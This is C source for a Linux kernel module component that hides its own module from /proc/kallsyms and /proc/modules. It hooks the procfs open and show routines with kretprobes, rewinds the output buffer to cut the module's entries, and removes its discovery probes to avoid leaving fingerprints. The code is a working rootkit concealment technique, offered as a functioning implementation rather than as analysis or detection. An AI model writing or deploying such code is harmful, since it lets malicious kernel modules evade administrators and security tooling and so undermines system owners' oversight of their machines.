// SPDX-License-Identifier: GPL-2.0
#include <linux/err.h>
#include <linux/fcntl.h>
#include <linux/fs.h>
#include <linux/kernel.h>
#include <linux/kprobes.h>
#include <linux/module.h>
#include <linux/seq_file.h>
#include <linux/string.h>
#include <linux/workqueue.h>

#include "compat.h"
#include "dfm_log.h"
#include "kallsyms_hide.h"

/*
 * Runtime procfs self-hiding.
 *
 * kallsyms_open/modules_open install a private struct seq_operations whose
 * show callback is the only stable handle on the file's formatting routine
 * (s_show and m_show are static and have common names).  Capture that callback
 * through short-lived kretprobes on the two open functions, then probe the
 * callback itself.  A module line is appended while m->count advances; on
 * return we rewind only that record.  No pointer to this module is retained
 * by the seq_file, so already-open descriptors stay valid after unload.
 *
 * ELF post-processing removes the module's defined symbol names as well; this
 * layer additionally covers _printk-formatted symbol dumps and the loading
 * window, and keeps /proc/modules from revealing the module list entry.
 */

#define DFM_HIDE_MAXACTIVE 64

struct dfm_hide_record {
	struct seq_file *seq;
	size_t old_count;
};

static struct kretprobe dfm_ksym_open_probe;
static struct kretprobe dfm_mod_open_probe;
static struct kretprobe dfm_ksym_show_probe;
static struct kretprobe dfm_mod_show_probe;
static bool dfm_ksym_open_live;
static bool dfm_mod_open_live;
static bool dfm_ksym_show_live;
static bool dfm_mod_show_live;
static unsigned long dfm_ksym_show_addr;
static unsigned long dfm_mod_show_addr;
static bool dfm_hide_ready;
static void dfm_hide_workfn(struct work_struct *work);
static DECLARE_WORK(dfm_hide_work, dfm_hide_workfn);

static bool dfm_hide_ours(struct seq_file *m, size_t old_count, size_t now)
{
	const char *name = THIS_MODULE->name;
	size_t name_len = strlen(name);
	size_t limit;
	size_t avail;
	size_t i;
	char *buf;

	if (!m || !m->buf || now <= old_count)
		return false;
	buf = m->buf;
	limit = now < m->size ? now : m->size;
	if (limit <= old_count)
		return false;
	avail = limit - old_count;

	/* /proc/modules: m_show() appends "name size ...".  Also match a
	 * page-boundary truncation of that first token. */
	if (avail > 0) {
		size_t cmp = avail < name_len ? avail : name_len;

		if (!memcmp(buf + old_count, name, cmp) &&
		    (avail <= name_len || buf[old_count + name_len] == ' '))
			return true;
	}

	/* /proc/kallsyms: s_show() appends "... name\t[modname]\n".  An
	 * identifier cannot contain '[', so this bracket marks a module
	 * record.  Match a truncation of "[name]" at the page boundary too. */
	for (i = old_count; i < limit; i++) {
		size_t after;

		if (buf[i] != '[')
			continue;
		after = limit - (i + 1);
		if (!after)
			return true;
		if (after <= name_len)
			return !memcmp(buf + i + 1, name, after);
		if (!memcmp(buf + i + 1, name, name_len) &&
		    buf[i + 1 + name_len] == ']')
			return true;
	}
	return false;
}

static int dfm_hide_show_entry(struct kretprobe_instance *ri,
			       struct pt_regs *regs)
{
	struct dfm_hide_record *record = (struct dfm_hide_record *)ri->data;
	struct seq_file *m = (struct seq_file *)regs->regs[0];

	record->seq = m;
	record->old_count = m ? m->count : 0;
	return 0;
}

static int dfm_hide_show_ret(struct kretprobe_instance *ri,
			     struct pt_regs *regs)
{
	struct dfm_hide_record *record = (struct dfm_hide_record *)ri->data;
	struct seq_file *m = record->seq;

	(void)regs;
	if (m && m->count > record->old_count &&
	    dfm_hide_ours(m, record->old_count, m->count))
		m->count = record->old_count;
	return 0;
}

static int dfm_hide_open_entry(struct kretprobe_instance *ri,
			       struct pt_regs *regs)
{
	*(struct file **)ri->data = (struct file *)regs->regs[1];
	return 0;
}

static int dfm_hide_open_ret_common(struct kretprobe_instance *ri,
				    struct pt_regs *regs, bool is_ksym)
{
	struct file *file = *(struct file **)ri->data;
	struct seq_file *m;
	unsigned long show;

	if (!file || regs_return_value(regs) != 0)
		return 0;
	m = file->private_data;
	if (!m || !m->op || !m->op->show)
		return 0;
	show = (unsigned long)m->op->show;
	if (is_ksym) {
		if (!READ_ONCE(dfm_ksym_show_addr)) {
			WRITE_ONCE(dfm_ksym_show_addr, show);
			schedule_work(&dfm_hide_work);
		}
	} else {
		if (!READ_ONCE(dfm_mod_show_addr)) {
			WRITE_ONCE(dfm_mod_show_addr, show);
			schedule_work(&dfm_hide_work);
		}
	}
	return 0;
}

static int dfm_hide_ksym_open_ret(struct kretprobe_instance *ri,
				  struct pt_regs *regs)
{
	return dfm_hide_open_ret_common(ri, regs, true);
}

static int dfm_hide_mod_open_ret(struct kretprobe_instance *ri,
				 struct pt_regs *regs)
{
	return dfm_hide_open_ret_common(ri, regs, false);
}

static bool dfm_hide_install_show(struct kretprobe *probe,
				  unsigned long addr, bool *live)
{
	memset(probe, 0, sizeof(*probe));
	probe->kp.addr = (kprobe_opcode_t *)addr;
	probe->entry_handler = dfm_hide_show_entry;
	probe->handler = dfm_hide_show_ret;
	probe->maxactive = DFM_HIDE_MAXACTIVE;
	probe->data_size = sizeof(struct dfm_hide_record);
	if (register_kretprobe(probe))
		return false;
	WRITE_ONCE(*live, true);
	return true;
}

static void dfm_hide_workfn(struct work_struct *work)
{
	unsigned long addr;

	(void)work;
	addr = READ_ONCE(dfm_ksym_show_addr);
	if (addr && !READ_ONCE(dfm_ksym_show_live))
		(void)dfm_hide_install_show(&dfm_ksym_show_probe, addr,
					    &dfm_ksym_show_live);
	addr = READ_ONCE(dfm_mod_show_addr);
	if (addr && !READ_ONCE(dfm_mod_show_live))
		(void)dfm_hide_install_show(&dfm_mod_show_probe, addr,
					    &dfm_mod_show_live);
}

static void dfm_hide_prepare(struct kretprobe *probe, const char *symbol,
			     kretprobe_handler_t handler)
{
	memset(probe, 0, sizeof(*probe));
	probe->kp.symbol_name = symbol;
	probe->entry_handler = dfm_hide_open_entry;
	probe->handler = handler;
	probe->maxactive = DFM_HIDE_MAXACTIVE;
	probe->data_size = sizeof(struct file *);
}

static void dfm_hide_cleanup(void)
{
	/*
	 * Discovery return handlers can schedule dfm_hide_work.  Quiesce both
	 * discovery probes first, then cancel the work they may have queued.
	 * On an init failure path this prevents a late open() from requeueing
	 * dfm_hide_work after cancel_work_sync() and outliving this module.
	 */
	if (dfm_ksym_open_live) {
		unregister_kretprobe(&dfm_ksym_open_probe);
		dfm_ksym_open_live = false;
	}
	if (dfm_mod_open_live) {
		unregister_kretprobe(&dfm_mod_open_probe);
		dfm_mod_open_live = false;
	}
	cancel_work_sync(&dfm_hide_work);
	if (dfm_ksym_show_live) {
		unregister_kretprobe(&dfm_ksym_show_probe);
		dfm_ksym_show_live = false;
	}
	if (dfm_mod_show_live) {
		unregister_kretprobe(&dfm_mod_show_probe);
		dfm_mod_show_live = false;
	}
	dfm_ksym_show_addr = 0;
	dfm_mod_show_addr = 0;
}

int dfm_kallsyms_hide_init(void)
{
	struct file *file;
	int ret;

	if (dfm_hide_ready)
		return 0;

	dfm_ksym_show_addr = 0;
	dfm_mod_show_addr = 0;
	dfm_hide_prepare(&dfm_ksym_open_probe, "kallsyms_open",
			 dfm_hide_ksym_open_ret);
	dfm_hide_prepare(&dfm_mod_open_probe, "modules_open",
			 dfm_hide_mod_open_ret);

	ret = register_kretprobe(&dfm_ksym_open_probe);
	if (ret)
		return ret;
	dfm_ksym_open_live = true;
	ret = register_kretprobe(&dfm_mod_open_probe);
	if (ret) {
		dfm_hide_cleanup();
		return ret;
	}
	dfm_mod_open_live = true;

	/* Opening each file runs its open routine and lets the return probe
	 * capture file->private_data->op->show.  We do not read anything. */
	file = filp_open("/proc/kallsyms", O_RDONLY, 0);
	if (!IS_ERR(file))
		filp_close(file, NULL);
	file = filp_open("/proc/modules", O_RDONLY, 0);
	if (!IS_ERR(file))
		filp_close(file, NULL);

	flush_work(&dfm_hide_work);
	if (!READ_ONCE(dfm_ksym_show_live) || !READ_ONCE(dfm_mod_show_live)) {
		dfm_err("procfs filtering unavailable: ksym=%d mod=%d\n",
			dfm_ksym_show_live ? 0 : -ENOENT,
			dfm_mod_show_live ? 0 : -ENOENT);
		dfm_hide_cleanup();
		return -ENOENT;
	}

	/* Discovery probes are no longer needed and would only add kprobe
	 * fingerprints to every later procfs open. */
	unregister_kretprobe(&dfm_ksym_open_probe);
	dfm_ksym_open_live = false;
	unregister_kretprobe(&dfm_mod_open_probe);
	dfm_mod_open_live = false;
	dfm_hide_ready = true;
	return 0;
}

void dfm_kallsyms_hide_exit(void)
{
	if (!dfm_hide_ready)
		return;
	dfm_hide_ready = false;
	dfm_hide_cleanup();
}
